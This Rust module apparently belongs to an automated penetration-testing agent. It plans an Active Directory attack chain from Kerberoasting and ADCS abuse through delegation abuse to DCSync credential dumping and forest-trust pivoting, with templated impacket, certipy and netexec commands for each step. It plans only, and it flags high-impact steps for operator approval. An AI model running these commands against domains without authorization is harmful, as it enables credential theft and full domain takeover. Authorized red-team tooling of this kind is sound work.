//! Dependency-gated Active Directory chain recipes.
//!
//! An AD compromise is a sequence of mutually dependent steps. This module
//! encodes that chain as recipes whose each step **requires** certain typed
//! receipts ([`crate::ad_evidence::AdReceipt`]) to already exist as facts, and
//! **produces** new ones. [`plan`] returns only the steps that are runnable now
//! (all prerequisites satisfied) and not already done — the same
//! "release a step only when the fact it depends on exists" discipline the
//! planner todolist uses, but over AD receipts instead of web findings.
//!
//! It plans; it never executes. Execution stays with the agents/tools, and
//! `high_impact` marks steps (ADCS abuse, delegation abuse, DCSync, trust) that
//! an operator-checkpoint layer should gate.

use serde::Serialize;
use std::collections::BTreeSet;

#[derive(Debug, Clone, Serialize)]
pub struct AdStep {
    pub id: &'static str,
    pub name: &'static str,
    /// Receipt kinds that must already be present (all of them).
    pub requires: Vec<&'static str>,
    /// Receipt kinds this step should yield.
    pub produces: Vec<&'static str>,
    pub tool_hint: &'static str,
    pub rationale: &'static str,
    /// High-impact steps a checkpoint layer should require explicit allow for.
    pub high_impact: bool,
}

pub fn recipes() -> Vec<AdStep> {
    vec![
        AdStep {
            id: "smb-auth",
            name: "Validate credentials / find admin hosts",
            requires: vec![],
            produces: vec!["ldapbind", "smbadmin"],
            tool_hint: "netexec smb <host> -u <user> -p '<pass>' (and ldap)",
            rationale: "Confirm the creds work and where they are local/domain admin before chaining.",
            high_impact: false,
        },
        AdStep {
            id: "kerberoast",
            name: "Kerberoast service accounts",
            requires: vec!["ldapbind"],
            produces: vec!["tgs"],
            tool_hint: "impacket-GetUserSPNs -request -dc-ip <dc> '<domain>/<user>:<pass>'",
            rationale: "With LDAP read, request TGS for SPNs and crack offline for a new principal.",
            high_impact: false,
        },
        AdStep {
            id: "asreproast",
            name: "AS-REP roast (no-preauth) accounts",
            requires: vec!["ldapbind"],
            produces: vec!["asrep"],
            tool_hint: "impacket-GetNPUsers -dc-ip <dc> '<domain>/' -usersfile users.txt",
            rationale: "Find accounts without Kerberos pre-auth and crack their AS-REP.",
            high_impact: false,
        },
        AdStep {
            id: "adcs-enum",
            name: "Enumerate vulnerable ADCS templates/CA",
            requires: vec!["ldapbind"],
            produces: vec!["adcs"],
            tool_hint: "certipy find -vulnerable -u <user>@<domain> -p '<pass>' -dc-ip <dc>",
            rationale: "Find ESC1-16 paths (enrollee SAN, Any Purpose, agent, web relay).",
            high_impact: false,
        },
        AdStep {
            id: "delegation-enum",
            name: "Find Kerberos delegation abuse paths",
            requires: vec!["ldapbind"],
            produces: vec!["delegation"],
            tool_hint: "bloodhound-python / netexec ldap --find-delegation",
            rationale: "Unconstrained/constrained/RBCD delegation can mint service tickets.",
            high_impact: false,
        },
        AdStep {
            id: "adcs-abuse",
            name: "Abuse ADCS template to obtain a credential/TGT",
            requires: vec!["adcs"],
            produces: vec!["tgt", "cred"],
            tool_hint: "certipy req -template <ESCx> ... then certipy auth -pfx <cert>",
            rationale: "Request a cert as a privileged principal and authenticate with it.",
            high_impact: true,
        },
        AdStep {
            id: "delegation-abuse",
            name: "Abuse delegation with getST",
            requires: vec!["delegation"],
            produces: vec!["smbadmin"],
            tool_hint: "impacket-getST -spn <spn> -impersonate <admin> ...",
            rationale: "Mint a service ticket impersonating an admin, then use it on the target.",
            high_impact: true,
        },
        AdStep {
            id: "dcsync",
            name: "DCSync domain credentials",
            requires: vec!["smbadmin"],
            produces: vec!["dcsync", "cred"],
            tool_hint: "impacket-secretsdump -just-dc-ntlm '<domain>/<user>:<pass>@<dc>'",
            rationale: "With replication rights / DC admin, dump krbtgt and domain hashes.",
            high_impact: true,
        },
        AdStep {
            id: "trust-hunt",
            name: "Cross-domain / forest trust abuse",
            requires: vec!["dcsync"],
            produces: vec!["forest"],
            tool_hint: "bloodhound / impacket-getST cross-domain, trust-key forgery",
            rationale: "Use collected trust keys/tickets to pivot into a trusted domain.",
            high_impact: true,
        },
    ]
}

/// Receipt kinds present in a set of fact strings (`ad:<kind>:...`).
pub fn receipt_kinds(facts: &[String]) -> BTreeSet<String> {
    facts
        .iter()
        .filter_map(|f| f.strip_prefix("ad:"))
        .filter_map(|r| r.split(':').next())
        .filter(|k| !k.is_empty())
        .map(|k| k.to_string())
        .collect()
}

/// The next AD steps whose prerequisites are satisfied and whose products are
/// not all present yet. Empty when the chain has nothing runnable.
pub fn plan(facts: &[String]) -> Vec<AdStep> {
    let have = receipt_kinds(facts);
    recipes()
        .into_iter()
        .filter(|s| s.requires.iter().all(|r| have.contains(*r)))
        .filter(|s| !s.produces.iter().all(|p| have.contains(*p)))
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(facts: &[&str]) -> Vec<&'static str> {
        let owned: Vec<String> = facts.iter().map(|s| s.to_string()).collect();
        plan(&owned).into_iter().map(|s| s.id).collect()
    }

    #[test]
    fn empty_state_only_offers_credential_validation() {
        let got = ids(&[]);
        assert_eq!(got, vec!["smb-auth"]);
    }

    #[test]
    fn ldapbind_unlocks_roasting_and_adcs() {
        let got = ids(&["ad:ldapbind:CORP\\u@10.0.0.5"]);
        assert!(got.contains(&"kerberoast"));
        assert!(got.contains(&"asreproast"));
        assert!(got.contains(&"adcs-enum"));
        assert!(!got.contains(&"dcsync"));
    }

    #[test]
    fn smbadmin_unlocks_dcsync_but_not_before() {
        assert!(!ids(&["ad:ldapbind:x@y"]).contains(&"dcsync"));
        let got = ids(&["ad:smbadmin:CORP\\a@10.0.0.5"]);
        assert!(got.contains(&"dcsync"));
    }

    #[test]
    fn produced_steps_are_not_offered_again() {
        // Once a step's products exist, it should not be re-planned.
        let got = ids(&["ad:ldapbind:x@y", "ad:tgs:svc@CORP"]);
        assert!(!got.contains(&"kerberoast"));
        assert!(got.contains(&"dcsync") || got.contains(&"adcs-enum"));
    }

    #[test]
    fn receipt_kinds_extracts_prefix() {
        let f = vec!["ad:adcs:ESC1@10.0.0.5".to_string(), "cred:x@y".to_string(), "ad:tgt:u@R".to_string()];
        let k = receipt_kinds(&f);
        assert!(k.contains("adcs"));
        assert!(k.contains("tgt"));
        assert!(!k.contains("cred"));
    }
}
